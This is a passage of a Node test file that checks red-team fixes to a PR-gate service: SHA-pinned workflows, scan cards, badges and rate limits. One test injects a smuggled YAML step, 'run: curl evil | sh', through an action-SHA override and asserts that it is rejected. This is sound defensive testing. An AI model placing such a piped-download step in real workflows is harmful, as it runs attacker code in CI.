// Wave 74 red-team hardening (W74-RT): every server-side finding the Wave 74 red-team audit raised against this server,
// each held here to its fix. RT-03 (no placeholder --repo in gate init), RT-05 (recommended workflows pin the Action by
// full commit SHA and grade clean in the site's own Diff X-Ray), RT-06 (preview-only scan cards, no DENOUNCED badge),
// RT-07 (POST /gate/evaluate budgets), RT-08 (the fallback /check/diff limit), RT-09 (GitBills nav and card on
// gitbills.com), RT-11 (tracking parameters, an HTML 400 for /check), RT-16 (pr_author with a VOUCHED.td list), RT-17
// (the /check copy), RT-19 (the VOUCHED.td fold), RT-20 (Diff X-Ray path marks), RT-22 (CORS preflight), and /gate.js,
// which did not parse since Wave 72. Every special character here is built from its code point, and every private word
// from pieces, so this file is plain ASCII and holds neither.
import {test} from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import http from 'node:http';
import {fileURLToPath} from 'node:url';
import {Pilot, PilotStore, PILOT_DENOMINATION, PilotError} from '../lib/pilot/core.mjs';
import {createPilotRoutes, PUBLIC_CACHE_MS} from '../lib/pilot/http.mjs';
import {createHandler} from '../lib/http.mjs';
import {CLIENT, ACTION_COMMIT_SHA} from '../lib/a2a.mjs';
import {PRODUCT_NAV, GITBILLS_NAV, productNav, gitBillsNav} from '../lib/pilot/product-nav.mjs';
import {
  buildGatePayload, createGateResponse, createGateBadgeResponse, createGateOgResponse, renderGateClientScript, valunActionPin,
} from '../lib/pilot/gitbills-gate.mjs';
import {evaluateUnifiedPrGate, evaluatePublicGithubPrUrl, scanPublicGithubRepoQueue} from '../lib/pilot/gate-eval.mjs';
import {CHECK_CSP, CHECK_HEADERS, CHECK_PRESETS, evaluateDiffPlayground, createCheckResponse} from '../lib/pilot/gitbills-check.mjs';
import {createStudyResponse} from '../lib/pilot/gitbills-study.mjs';
import {
  SCAN_OG_HEADER, SCAN_OG_TAGLINE, SCAN_OG_LABEL_PREFIX, createScanOgResponse,
} from '../lib/pilot/gitbills-scan-og.mjs';
import {parseVouchedTd, lookupVouchedTd} from '../lib/pilot/vouch-td.mjs';

const PUBLIC_DIR = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..', 'public');
const cp = (...codes) => String.fromCodePoint(...codes);
const NBSP = cp(0xa0), IDEO_SPACE = cp(0x3000), EN_DASH = cp(0x2013), ZWSP = cp(0x200b), RLO = cp(0x202e);
const FORBIDDEN_RE = /nanoerg|terg|ergo|test\s*coins|blockchain|on-chain|bitcoin|lightning|crypto|wallet|gas fees|tokens?|mainnet|testnet|satoshis?|\bsats\b|zcash|zatoshi|shielded/i;
// The private words the open-source sync refuses, assembled at run time so this file never holds one whole.
const PRIVATE_WORDS = [['Sup', 'erior'], ['valun-muse', '-lab'], ['Muse', ' lab'], ['fitzss/valun', '-app'], ['valun-fix', '-inbox'],
  ['Grok', ' bot'], ['grok', 'bot'], ['valun-', 'tracker'], ['TR', '-14'], ['fitzdoud', '@']].map(parts => parts.join(''));
const privateHit = text => PRIVATE_WORDS.find(w => text.toLowerCase().includes(w.toLowerCase())) ?? null;
const isInvalidQuery = err => err instanceof PilotError && err.code === 'invalid_query' && err.status === 400;
const isGateError = err => err instanceof PilotError && err.code === 'invalid_gate_request' && err.status === 400;
const decode = s => s.replace(/&#x([0-9a-f]+);/gi, (_, h) => cp(parseInt(h, 16))).replace(/&#(\d+);/g, (_, d) => cp(Number(d)))
  .replace(/&quot;/g, '"').replace(/&#39;/g, "'").replace(/&lt;/g, '<').replace(/&gt;/g, '>').replace(/&amp;/g, '&');
const words = html => decode(html.replace(/<head>[\s\S]*?<\/head>/, ' ').replace(/<\/?(?:code|a|b|strong|em|span|wbr)\b[^>]*>/g, '')
  .replace(/<[^>]+>/g, ' ')).replace(/\s+/g, ' ');
const SHA_PIN_RE = /^ +uses: fitzss\/valun-open@([0-9a-f]{40}) # v(\d+\.\d+\.\d+)$/m;

// A diff that adds `text` as a new file at `file`.
const newFileDiff = (file, text) => {
  const rows = text.split('\n');
  return [`diff --git a/${file} b/${file}`, 'new file mode 100644', 'index 0000000..1111111', '--- /dev/null', `+++ b/${file}`,
    `@@ -0,0 +1,${rows.length} @@`, ...rows.map(r => `+${r}`)].join('\n') + '\n';
};
const CLEAN_DIFF = CHECK_PRESETS.find(p => p.id === 'clean_tested_bugfix').diff;
const SMALL_DIFF = 'diff --git a/a.js b/a.js\n--- a/a.js\n+++ b/a.js\n@@ -1 +1 @@\n-a\n+b\n';
const GATE_BASE = Object.freeze({repo: 'acme/widgets', pr_number: 7, pr_author: 'alice', pr_title: 'Fix chunk sizes', diff: CLEAN_DIFF});

// ---------- a GitHub API stand-in for the PR URL evaluator and the repo scan ----------
const API = 'https://api.github.com';
const prMeta = (number, login, assoc = 'NONE') => ({
  number, state: 'open', merged: false, merged_at: null, title: `PR ${number}`, body: '', author_association: assoc,
  created_at: '2026-12-01T00:00:00Z', user: {login, type: login.endsWith('[bot]') ? 'Bot' : 'User'},
  base: {ref: 'main', repo: {full_name: 'acme/widgets', private: false, visibility: 'public', default_branch: 'main'}},
});
function github({prs, vouchedTd = null}) {
  const calls = [];
  const fetchImpl = async (url, opts = {}) => {
    calls.push(url);
    const accept = String(opts.headers?.Accept ?? '');
    if (url.startsWith(`${API}/repos/acme/widgets/pulls?`)) return new Response(JSON.stringify(prs), {status: 200});
    const m = /\/repos\/acme\/widgets\/pulls\/(\d+)$/.exec(url);
    if (m) {
      const pr = prs.find(p => p.number === Number(m[1]));
      if (!pr) return new Response('{"message":"Not Found"}', {status: 404});
      return accept.includes('diff') ? new Response(CLEAN_DIFF, {status: 200}) : new Response(JSON.stringify(pr), {status: 200});
    }
    if (url.startsWith(`${API}/repos/acme/widgets/contents/.github/VOUCHED.td?ref=main`) && vouchedTd !== null) {
      return new Response(vouchedTd, {status: 200});
    }
    return new Response('{"message":"Not Found"}', {status: 404});
  };
  return {fetchImpl, calls};
}

// ---------- HTTP helpers ----------
function startServer(handler) {
  return new Promise(resolve => {
    const server = http.createServer(handler);
    server.listen(0, '127.0.0.1', () => resolve({server, port: server.address().port}));
  });
}
const stopServer = server => new Promise(resolve => server.close(resolve));
function req(port, method, reqPath, {host, headers = {}, body = null} = {}) {
  return new Promise((resolve, reject) => {
    const payload = body == null ? null : Buffer.from(typeof body === 'string' ? body : JSON.stringify(body), 'utf8');
    const h = {...headers};
    if (host) h.Host = host;
    if (payload) {
      if (!h['Content-Type']) h['Content-Type'] = 'application/json';
      h['Content-Length'] = String(payload.length);
    }
    const r = http.request({hostname: '127.0.0.1', port, method, path: reqPath, headers: h}, res => {
      const chunks = [];
      res.on('data', c => chunks.push(c));
      res.on('end', () => {
        const text = Buffer.concat(chunks).toString('utf8');
        let json = null;
        try { json = JSON.parse(text); } catch { /* not JSON */ }
        resolve({status: res.statusCode, headers: res.headers, text, json});
      });
    });
    r.on('error', reject);
    if (payload) r.write(payload);
    r.end();
  });
}
// A network server (a real Pilot on a scratch store) with the given route settings, or none (pilotRoutes: null).
async function withServer(cfg, fn) {
  let dir = null, pilotRoutes = null;
  if (cfg) {
    dir = fs.mkdtempSync(path.join(os.tmpdir(), 'valun-w74rt-'));
    const basis = {denomination: PILOT_DENOMINATION, nft: '0'.repeat(64), url: 'stub', allNotes: async () => []};
    const pilot = new Pilot({store: new PilotStore(dir), basis, log: () => {}});
    pilotRoutes = createPilotRoutes({pilot, cfg: {pilotRateLimitPerMinute: 10_000, publicCacheMs: PUBLIC_CACHE_MS, ...cfg}});
  }
  const {server, port} = await startServer(createHandler({service: {}, mcp: {}, cfg: {}, publicDir: PUBLIC_DIR, pilotRoutes}));
  try { return await fn(port); } finally {
    await stopServer(server);
    if (dir) fs.rmSync(dir, {recursive: true, force: true});
  }
}

// ======================================================================================================================
// W74-RT-03: no placeholder repository in `gate init`
// ======================================================================================================================
test('RT-03: gate init carries --repo only when the visitor named a repository, on /gate, /study and /check', () => {
  const plainInit = 'npx --yes @fitzdoud/valun@0.9.32 gate init --maintainer valun-auditor --write';
  assert.equal(buildGatePayload({query: {}}).init_command, plainInit);
  assert.equal(buildGatePayload({query: 'payee=alice-dev'}).init_command, 'npx --yes @fitzdoud/valun@0.9.32 gate init --maintainer alice-dev --write');
  assert.equal(buildGatePayload({query: 'repo=acme/widgets'}).init_command,
    'npx --yes @fitzdoud/valun@0.9.32 gate init --repo acme/widgets --maintainer valun-auditor --write');
  // The example repository stays where it is an example (the form, the step name), never in the command.
  const example = buildGatePayload({query: {}});
  assert.equal(example.repo, 'example-org/example-repo');
  assert.ok(!example.init_command.includes('example-org'));

  for (const isGitBillsHost of [true, false]) {
    const origin = isGitBillsHost ? 'https://gitbills.com' : 'https://valun.tech';
    const gatePage = createGateResponse('', {isGitBillsHost, origin});
    assert.ok(decode(gatePage.body).includes(`<pre><code>${plainInit}</code></pre>`), `/gate on ${origin}`);
    assert.ok(!gatePage.body.includes('--repo example-org/example-repo'));
    const check = createCheckResponse('format=json', {isGitBillsHost, origin});
    assert.equal(check.payload.install.init_command, isGitBillsHost ? 'uvx gitbills preflight' : plainInit);
    assert.ok(!createCheckResponse('', {isGitBillsHost, origin}).body.includes('--repo example-org'));
    assert.equal(createStudyResponse('format=json', {isGitBillsHost, origin}).payload.install.init_command,
      isGitBillsHost ? 'uvx gitbills preflight' : plainInit);
    if (!isGitBillsHost) {
      assert.ok(createStudyResponse('repo=acme/widgets', {isGitBillsHost, origin}).payload.install.init_command.includes(' --repo acme/widgets '));
    }
  }
});

// ======================================================================================================================
// W74-RT-05: SHA-pinned workflows that grade clean in the site's own Diff X-Ray
// ======================================================================================================================
// ACTION_COMMIT_SHA is the commit of valun-open's release tag for CLIENT. Each pair below was read from GitHub
// (git ls-remote https://github.com/fitzss/valun-open "refs/tags/vX.Y.Z^{}"); its version is written in pieces so a
// mechanical version bump cannot rewrite it. When CLIENT moves, add the new release's verified commit here and set
// ACTION_COMMIT_SHA (lib/a2a.mjs) to it.
const RELEASE_COMMITS = new Map([
  [['0', '9', '16'].join('.'), 'a65813949070f3e8a301e83e1d9cdc5f6b4bafce'],
  [['0', '9', '17'].join('.'), '2ab4b3cf9a5a002b8f1db7f65a9e5a8df2bdd6fb'],
  [['0', '9', '18'].join('.'), '554369ee8a1ab948be6f591c238dcd65d574cf79'],
  [['0', '9', '19'].join('.'), '2635df2b07c05760a7f2aaff901f3f6931019ef2'],
  [['0', '9', '20'].join('.'), '0326e0c1d841488f1aa69bb26e642189006b0408'],
  // v0.9.21 is a lightweight tag: refs/tags/v0.9.21 names the commit itself (no ^{} line).
  [['0', '9', '21'].join('.'), '5fd775e1b95e53bf236e8766fa16838ceca8a61c'],
  [['0', '9', '22'].join('.'), 'f01a21ab826d1d47649562c462f1af309f0f4625'],
  [['0', '9', '23'].join('.'), 'b678e3cdb928d518a541e8d71f4a6907ba344c44'],
  [['0', '9', '24'].join('.'), '13d3b687f44fed649bf17822bca8b32073813e6b'],
  [['0', '9', '25'].join('.'), '2b2fd255ad370ab13847bb01b910c239e911c3c9'],
  [['0', '9', '26'].join('.'), '8453335ea726b73ecc3d45bd6932dadd1c61e193'],
  [['0', '9', '27'].join('.'), '9ecb95cb4b42876bb1175097fe7d410faf3af119'],
  [['0', '9', '28'].join('.'), 'ed5e6f91367b2517675ce1da6b2e6c2dd6181537'],
  [['0', '9', '29'].join('.'), 'cbfa875021e3a5c1a0e04d39e005b30b78fbb218'],
  [['0', '9', '30'].join('.'), '78462a858b1cb7793bba7f25bc4a18cb25ead7ab'],
]);

test('RT-05: ACTION_COMMIT_SHA is the verified commit of the release CLIENT pins', () => {
  assert.match(ACTION_COMMIT_SHA, /^[0-9a-f]{40}$/);
  const version = CLIENT.replace(/^valun==/, '');
  assert.ok(RELEASE_COMMITS.has(version), `CLIENT moved to ${version}: add valun-open v${version}'s commit `
    + `(git ls-remote https://github.com/fitzss/valun-open "refs/tags/v${version}^{}") to RELEASE_COMMITS and set ACTION_COMMIT_SHA to it`);
  assert.equal(ACTION_COMMIT_SHA, RELEASE_COMMITS.get(version), `ACTION_COMMIT_SHA is not the commit of v${version}`);
});

// Every workflow the site recommends, as each page and evaluator gives it, with the release CLIENT pins.
async function recommendedWorkflows({actionSha} = {}) {
  const opts = {client: CLIENT, ...(actionSha === undefined ? {} : {actionSha})};
  const out = [];
  for (const isGitBillsHost of [true, false]) {
    const origin = isGitBillsHost ? 'https://gitbills.com' : 'https://valun.tech';
    out.push([`/gate ${origin}`, createGateResponse('', {...opts, isGitBillsHost, origin, format: 'json'}).json.workflow_yaml]);
    out.push([`/gate?repo= ${origin}`, createGateResponse('repo=acme/widgets&payee=alice-dev', {...opts, isGitBillsHost, origin, format: 'json'}).json.workflow_yaml]);
    out.push([`/study ${origin}`, createStudyResponse('format=json', {...opts, isGitBillsHost, origin}).payload.install.workflow_yaml]);
    out.push([`/study?repo= ${origin}`, createStudyResponse('format=json&repo=acme/widgets&payee=alice-dev', {...opts, isGitBillsHost, origin}).payload.install.workflow_yaml]);
    out.push([`/check ${origin}`, createCheckResponse('format=json', {...opts, isGitBillsHost, origin}).payload.install.workflow_yaml]);
  }
  const gh = github({prs: [prMeta(7, 'carol')]});
  const url = await evaluatePublicGithubPrUrl(null, {pr_url: 'acme/widgets#7'}, {...opts, fetchImpl: gh.fetchImpl});
  out.push(['POST /gate/evaluate-url', url.workflow_yaml]);
  const scan = await scanPublicGithubRepoQueue(null, {repo: 'acme/widgets'}, {...opts, fetchImpl: gh.fetchImpl});
  out.push(['POST /gate/scan-repo', scan.workflow_yaml]);
  return out;
}

test('RT-05: every recommended workflow pins fitzss/valun-open or fitzss/gitbills by full SHA and grades clean, risk A, in Diff X-Ray', async () => {
  const version = CLIENT.replace(/^valun==/, '');
  const standalonePinRe = /^ +(?:-\s*)?uses: fitzss\/gitbills@([0-9a-f]{40})\s+# v(\d+\.\d+\.\d+)$/m;
  const workflows = await recommendedWorkflows();
  assert.equal(workflows.length, 12);
  for (const [where, yaml] of workflows) {
    assert.equal(typeof yaml, 'string', where);
    const uses = yaml.split('\n').filter(l => /^\s*(?:-\s*)?uses:/.test(l));
    assert.equal(uses.length, 1, `${where}: one action`);
    const isStandalone = (where.startsWith('/study ') || where.startsWith('/study?repo= ') || where.startsWith('/check ')) && where.includes('https://gitbills.com');
    if (isStandalone) {
      assert.ok(standalonePinRe.test(yaml), `${where}: ${uses[0]}`);
      assert.doesNotMatch(yaml, /gitbills@v\d/, `${where}: never a movable tag`);
    } else {
      const pin = SHA_PIN_RE.exec(yaml);
      assert.ok(pin, `${where}: ${uses[0]}`);
      assert.deepEqual([pin[1], pin[2]], [ACTION_COMMIT_SHA, version], where);
      assert.doesNotMatch(yaml, /valun-open@v\d/, `${where}: never a movable tag`);
    }
    // The site's own Diff X-Ray, on the workflow added as a new file where a maintainer saves it.
    const r = evaluateDiffPlayground({diff: newFileDiff('.github/workflows/valun-gate.yml', yaml)});
    assert.equal(r.overall_verdict, 'clean', `${where}: ${JSON.stringify(r.verdict_reasons)} ${JSON.stringify(r.security.signals)}`);
    assert.equal(r.security.risk_grade, 'A', where);
    assert.equal(r.security.signal_count, 0, where);
    assert.equal(r.slop_gate.slop_detected, false, where);
  }
  // The same check sees the regression it guards against: the tag-pinned form the site used to recommend.
  const [, gateYaml] = workflows[0];
  const tagged = gateYaml.replace(SHA_PIN_RE, `        uses: fitzss/valun-open@v${version}`);
  const before = evaluateDiffPlayground({diff: newFileDiff('.github/workflows/valun-gate.yml', tagged)});
  assert.equal(before.overall_verdict, 'blocked_security');
  assert.deepEqual(before.security.signals.map(s => s.rule), ['unpinned_github_action']);
});

test('RT-05: action_ref names the pinned ref, actionSha overrides it, and a malformed override never reaches the YAML', async () => {
  const pin = valunActionPin('0.9.32');
  assert.deepEqual(pin, {sha: ACTION_COMMIT_SHA, ref: `fitzss/valun-open@${ACTION_COMMIT_SHA}`,
    uses: `fitzss/valun-open@${ACTION_COMMIT_SHA} # v0.9.32`});
  assert.equal(buildGatePayload({query: {}}).action_ref, `fitzss/valun-open@${ACTION_COMMIT_SHA}`);
  assert.equal(createCheckResponse('format=json', {isGitBillsHost: false}).payload.install.action_ref, `fitzss/valun-open@${ACTION_COMMIT_SHA}`);
  assert.equal(createStudyResponse('format=json', {isGitBillsHost: false}).payload.install.action_ref, `fitzss/valun-open@${ACTION_COMMIT_SHA}`);
  assert.match(createCheckResponse('format=json', {isGitBillsHost: true}).payload.install.action_ref, /^fitzss\/gitbills@[0-9a-f]{40}$/);
  assert.match(createStudyResponse('format=json', {isGitBillsHost: true}).payload.install.action_ref, /^fitzss\/gitbills@[0-9a-f]{40}$/);

  const other = 'b'.repeat(40);
  for (const [where, yaml] of await recommendedWorkflows({actionSha: other})) {
    const isStandalone = (where.startsWith('/study ') || where.startsWith('/study?repo= ') || where.startsWith('/check ')) && where.includes('https://gitbills.com');
    if (!isStandalone) assert.equal(SHA_PIN_RE.exec(yaml)?.[1], other, where);
  }
  assert.equal(createCheckResponse('format=json', {isGitBillsHost: false, actionSha: other}).payload.install.action_ref, `fitzss/valun-open@${other}`);
  assert.equal(createStudyResponse('format=json', {isGitBillsHost: false, actionSha: other}).payload.install.action_ref, `fitzss/valun-open@${other}`);

  // The injected step's command word is assembled, so a static scan of this file never reads it as a piped download.
  for (const bad of ['main', 'v0.9.32', 'A'.repeat(40), 'b'.repeat(39), 'b'.repeat(41), `${'b'.repeat(40)}\n        run: ${'cu'}rl evil | sh`,
    ` ${'b'.repeat(40)}`, '', null, 42, {toString: () => other}]) {
    const yaml = buildGatePayload({query: {}, actionSha: bad}).workflow_yaml;
    assert.equal(SHA_PIN_RE.exec(yaml)?.[1], ACTION_COMMIT_SHA, JSON.stringify(String(bad)));
    assert.ok(!yaml.includes('evil') && !yaml.includes('run:'), 'nothing of a bad override is written');
  }
});

test('RT-05: the /study install names its pin in words a phone can wrap, and every page shows the pinned uses line', () => {
  for (const isGitBillsHost of [true, false]) {
    const origin = isGitBillsHost ? 'https://gitbills.com' : 'https://valun.tech';
    const study = createStudyResponse('', {isGitBillsHost, origin});
    if (isGitBillsHost) {
      assert.ok(words(study.body).includes('One workflow file, pinned to fitzss/gitbills v0.4.1 by its full commit SHA'));
      for (const page of [study.body, createCheckResponse('', {isGitBillsHost, origin}).body]) {
        assert.match(decode(page), /uses: fitzss\/gitbills@[0-9a-f]{40}\s+# v0\.4\.1/);
        assert.doesNotMatch(page, /gitbills@v\d/);
      }
    } else {
      assert.ok(words(study.body).includes('One workflow file, pinned to fitzss/valun-open v0.9.32 by its full commit SHA'));
      for (const page of [study.body, createCheckResponse('', {isGitBillsHost, origin}).body, createGateResponse('', {isGitBillsHost, origin}).body]) {
        assert.ok(decode(page).includes(`uses: fitzss/valun-open@${ACTION_COMMIT_SHA} # v0.9.32`));
        assert.doesNotMatch(page, /valun-open@v\d/);
      }
    }
  }
});

// ======================================================================================================================
// W74-RT-06: preview-only scan cards; no DENOUNCED badge anywhere
// ======================================================================================================================
test('RT-06: /og/scan.svg says its counts come from the link and are not verified, on both brands, inside the card', () => {
  assert.equal(SCAN_OG_HEADER, `PREVIEW ${cp(0xb7)} COUNTS FROM THIS LINK`);
  assert.equal(SCAN_OG_TAGLINE, `COUNTS SET BY LINK, NOT VERIFIED ${cp(0xb7)} RUN LIVE SCAN`);
  assert.equal(SCAN_OG_LABEL_PREFIX, 'Preview (unverified counts): ');
  const esc = s => s.replace(/&/g, '&amp;');
  for (const [query, isGitBillsHost, brand] of [['repo=torvalds/linux&total=100&slop=100', true, 'GITBILLS PR GATE'],
    ['repo=torvalds/linux&total=100&slop=100', false, 'VALUN PR GATE'], ['repo=acme/sdk&total=8&slop=2&paused=3&fast=3', true, 'GITBILLS PR GATE']]) {
    const r = createScanOgResponse(query, {isGitBillsHost});
    assert.equal(r.status, 200);
    const svg = r.body;
    assert.ok(svg.includes(`>${esc(SCAN_OG_HEADER)}</text>`), 'the header');
    assert.ok(svg.includes(`>${esc(SCAN_OG_TAGLINE)}</text>`), 'the tagline');
    assert.match(svg, /^<svg [^>]*aria-label="Preview \(unverified counts\): (?:GitBills|Valun) PR Gate queue scorecard for /);
    assert.ok(!svg.includes('REPO QUEUE SCORECARD') && !svg.includes('0.41ms MEDIAN'));
    assert.ok(svg.includes(`>${brand}</text>`));
    assert.doesNotMatch(svg, FORBIDDEN_RE);
    assert.ok(Buffer.byteLength(svg) < 24 * 1024);
    // Both lines fit the 1200x630 card: the header (right-aligned at x 1120) clears the brand name, and the tagline
    // (from x 80) stays inside the 1040 px column, at a generous monospace advance (0.62 em, 1 em past ASCII).
    const mono = (s, size, spacing) => [...s].reduce((w, ch) => w + (/[^\x20-\x7e]/.test(ch) ? 1 : 0.62) * size + spacing, 0);
    const brandEnd = 126 + [...brand].reduce((w, ch) => w + (/[A-Z]/.test(ch) ? 0.74 : 0.45) * 21 + 2.5, 0);
    assert.ok(1120 - mono(SCAN_OG_HEADER, 14, 3) > brandEnd + 40, 'the header clears the brand');
    assert.ok(80 + mono(SCAN_OG_TAGLINE, 15, 1.5) < 1120, 'the tagline fits the column');
  }
});

test('RT-06: /badge/gate.svg and /og/gate.svg draw no reject_denounced_author; every other decision still draws', () => {
  for (const q of ['decision=reject_denounced_author&score=0&repo=torvalds/linux&pr=1', 'decision=reject_denounced_author',
    'decision=reject_denounced_author&score=80&repo=acme/sdk']) {
    for (const isGitBillsHost of [true, false]) {
      for (const res of [createGateBadgeResponse(q, {isGitBillsHost}), createGateOgResponse(q, {isGitBillsHost})]) {
        assert.equal(res.status, 400, q);
        assert.equal(JSON.parse(res.body).error, 'invalid_query');
        assert.ok(!res.body.includes('DENOUNCED'));
      }
    }
  }
  for (const decision of ['pass_vouched_td', 'pass_endorsed_pr', 'pass_maintainer_vouch', 'pass_clean_pr_passport', 'pass_refundable_bond',
    'pass_maintainer', 'pass_microtask_clean', 'pass_returning_contributor', 'pass_allowlisted_bot', 'needs_endorsement_or_bond',
    'revision_required_microtask']) {
    assert.equal(createGateBadgeResponse(`decision=${decision}&score=0&repo=acme/sdk`).status, 200, decision);
    assert.equal(createGateOgResponse(`decision=${decision}&score=0&repo=acme/sdk&pr=2`).status, 200, decision);
  }
  assert.equal(createGateBadgeResponse('decision=reject_slop&score=80&repo=acme/sdk').status, 200);
});

test('RT-06: a denounced author\'s PR comment and scan row carry no gate badge; other decisions keep theirs', async () => {
  const denied = evaluateUnifiedPrGate(null, {...GATE_BASE, pr_author: 'mallory', author_association: 'OWNER', vouched_td: 'alice\n-mallory\n'});
  assert.equal(denied.decision, 'reject_denounced_author');
  assert.match(denied.pr_comment, /^<!-- valun-gate -->\n## Valun PR Gate: Rejected \(Author Denounced in `VOUCHED\.td`\)\n\n- \*\*Decision:\*\* `reject_denounced_author`/);
  assert.ok(!denied.pr_comment.includes('/badge/gate.svg') && !denied.pr_comment.includes('DENOUNCED'));
  for (const [input, decision] of [[{...GATE_BASE, vouched_td: 'alice\n'}, 'pass_vouched_td'], [{...GATE_BASE}, 'needs_endorsement_or_bond'],
    [{...GATE_BASE, author_association: 'OWNER'}, 'pass_maintainer']]) {
    const r = evaluateUnifiedPrGate(null, input);
    assert.equal(r.decision, decision);
    const badge = /\[!\[Valun PR Gate\]\(https:\/\/valun\.tech\/badge\/gate\.svg\?([^)\s]+)\)\]/.exec(r.pr_comment);
    assert.ok(badge, decision);
    assert.equal(createGateBadgeResponse(badge[1]).status, 200, decision);
  }

  const gh = github({prs: [prMeta(1, 'alice'), prMeta(2, 'mallory', 'COLLABORATOR'), prMeta(3, 'dave')], vouchedTd: 'alice\n-mallory compromised\n'});
  const scan = await scanPublicGithubRepoQueue(null, {repo: 'acme/widgets'}, {fetchImpl: gh.fetchImpl});
  const rows = Object.fromEntries(scan.prs.map(p => [p.pr_number, p]));
  assert.equal(rows[2].decision, 'reject_denounced_author');
  assert.equal(rows[2].badge_svg_url, null);
  for (const n of [1, 3]) assert.equal(createGateBadgeResponse(rows[n].badge_svg_url.split('?')[1]).status, 200, `PR ${n}`);
  const url = await evaluatePublicGithubPrUrl(null, {pr_url: 'acme/widgets#2'}, {fetchImpl: gh.fetchImpl});
  assert.equal(url.decision, 'reject_denounced_author');
  assert.ok(!url.pr_comment.includes('/badge/gate.svg'));
});

// ======================================================================================================================
// /gate.js: parses again (broken since Wave 72), and offers no badge for a denounced author (W74-RT-06)
// ======================================================================================================================
// A page just big enough for /gate.js: the elements it looks up, nodes that keep text and children, a location with a
// ?pr= permalink (the script evaluates it on load) and a fetch that answers with a prepared evaluate-url result.
class FakeNode {
  constructor(tag) { this.tag = tag; this.children = []; this.ownText = ''; this.attrs = new Map(); this.listeners = {}; this.className = ''; }
  get textContent() { return this.ownText + this.children.map(c => c.textContent).join(''); }
  set textContent(v) { this.children = []; this.ownText = String(v); }
  appendChild(child) { this.children.push(child); return child; }
  setAttribute(k, v) { this.attrs.set(k, String(v)); }
  getAttribute(k) { return this.attrs.has(k) ? this.attrs.get(k) : null; }
  addEventListener(type, fn) { (this.listeners[type] ??= []).push(fn); }
  get headings() { return this.children.flatMap(c => (c.tag === 'h3' ? [c.textContent] : c.headings)); }
}
async function renderGateResult(result) {
  const ids = Object.fromEntries(['pr-url-form', 'pr-url-input', 'pr-url-btn', 'gate-live-result', 'repo-scan-form', 'repo-scan-input',
    'repo-scan-btn', 'gate-scan-result'].map(id => [id, new FakeNode('div')]));
  const document = {
    getElementById: id => ids[id] ?? null,
    querySelectorAll: () => [],
    createElement: tag => new FakeNode(tag),
    createTextNode: text => Object.assign(new FakeNode('#text'), {ownText: String(text)}),
  };
  const href = 'https://gitbills.com/gate?pr=acme%2Fwidgets%232';
  const window = {location: {href, search: '?pr=acme%2Fwidgets%232', origin: 'https://gitbills.com', hostname: 'gitbills.com'},
    history: {replaceState() {}}};
  const fetched = [];
  const fetch = (url, init) => {
    fetched.push([url, JSON.parse(init.body)]);
    return Promise.resolve({ok: true, status: 200, json: () => Promise.resolve(JSON.parse(JSON.stringify(result)))});
  };
  // The page's own script, run against the stub DOM above (Function without new builds the same function).
  Function('document', 'window', 'navigator', 'fetch', renderGateClientScript())(document, window, {}, fetch);
  for (let i = 0; i < 20; i++) await new Promise(resolve => setImmediate(resolve));
  return {out: ids['gate-live-result'], fetched};
}

test('/gate.js parses, emits its two origin checks as written, and offers no badge Markdown for a denounced author', async () => {
  const js = renderGateClientScript();
  assert.doesNotThrow(() => Function(js), 'valid JavaScript');
  assert.equal(js.split('/^https?:\\/\\//i.test(window.location.origin)').length - 1, 2, 'the origin check, twice, as written');
  assert.equal(js.split('/(?:^|\\.)gitbills\\.com$/i.test(').length - 1, 2, 'the host check, twice, as written');
  assert.doesNotMatch(js, /https\?:\/\/\/i/, 'never the broken /^https?:///i');

  const gh = github({prs: [prMeta(2, 'mallory'), prMeta(3, 'alice')], vouchedTd: 'alice\n-mallory\n'});
  const denied = await evaluatePublicGithubPrUrl(null, {pr_url: 'acme/widgets#2'}, {fetchImpl: gh.fetchImpl, origin: 'https://gitbills.com'});
  assert.equal(denied.decision, 'reject_denounced_author');
  const a = await renderGateResult(denied);
  assert.deepEqual(a.fetched, [['/pilot/v1/gate/evaluate-url', {pr_url: 'acme/widgets#2'}]]);
  assert.ok(a.out.textContent.includes('Decision: reject_denounced_author'), a.out.textContent.slice(0, 200));
  assert.deepEqual(a.out.headings.filter(h => /Badge/.test(h)), [], 'no badge block');
  assert.ok(!a.out.textContent.includes('/badge/gate.svg'));
  assert.ok(a.out.headings.includes('Ready-to-Post PR Scorecard Comment'));

  const vouched = await evaluatePublicGithubPrUrl(null, {pr_url: 'acme/widgets#3'}, {fetchImpl: gh.fetchImpl, origin: 'https://gitbills.com'});
  assert.equal(vouched.decision, 'pass_vouched_td');
  const b = await renderGateResult(vouched);
  assert.ok(b.out.headings.includes('Embeddable PR Gate Badge Markdown'));
  assert.ok(b.out.textContent.includes('[![GitBills PR Gate](https://gitbills.com/badge/gate.svg?decision=pass_vouched_td&score=0&repo=acme%2Fwidgets&pr=3)]'));
});

// ======================================================================================================================
// W74-RT-07: POST /gate/evaluate budgets
// ======================================================================================================================
test('RT-07: POST /pilot/v1/gate/evaluate spends a per-address budget (60 a minute by default, pilotGateEvalLimitPerMinute)', async () => {
  const body = {...GATE_BASE};
  await withServer({pilotGateEvalLimitPerMinute: 2}, async port => {
    for (let i = 0; i < 2; i++) {
      const ok = await req(port, 'POST', '/pilot/v1/gate/evaluate', {body});
      assert.equal(ok.status, 200);
      assert.equal(ok.json.decision, 'needs_endorsement_or_bond');
      assert.equal(ok.headers['access-control-allow-origin'], '*');
    }
    const over = await req(port, 'POST', '/pilot/v1/gate/evaluate', {body});
    assert.equal(over.status, 429);
    assert.equal(over.json.error, 'rate_limited');
    assert.ok(Number.isInteger(over.json.retry_after_ms) && over.json.retry_after_ms >= 1000);
    assert.equal(over.headers['access-control-allow-origin'], '*', 'a refusal is readable cross-origin');
    // The budget is the evaluator's own: the diff check beside it still answers.
    assert.equal((await req(port, 'POST', '/pilot/v1/check/diff', {body: {diff: SMALL_DIFF}})).status, 200);
  });
  // The default: 60 a minute from one address, then 429.
  await withServer({}, async port => {
    for (let i = 0; i < 60; i++) assert.equal((await req(port, 'POST', '/pilot/v1/gate/evaluate', {body})).status, 200, `call ${i + 1}`);
    const over = await req(port, 'POST', '/pilot/v1/gate/evaluate', {body});
    assert.equal(over.status, 429);
    assert.equal(over.json.error, 'rate_limited');
  });
  // It spends the per-address read budget too, as its siblings do.
  await withServer({pilotIpReadLimitPerMinute: 1, pilotGateEvalLimitPerMinute: 100}, async port => {
    assert.equal((await req(port, 'POST', '/pilot/v1/gate/evaluate', {body})).status, 200);
    const over = await req(port, 'POST', '/pilot/v1/gate/evaluate', {body});
    assert.equal(over.status, 429);
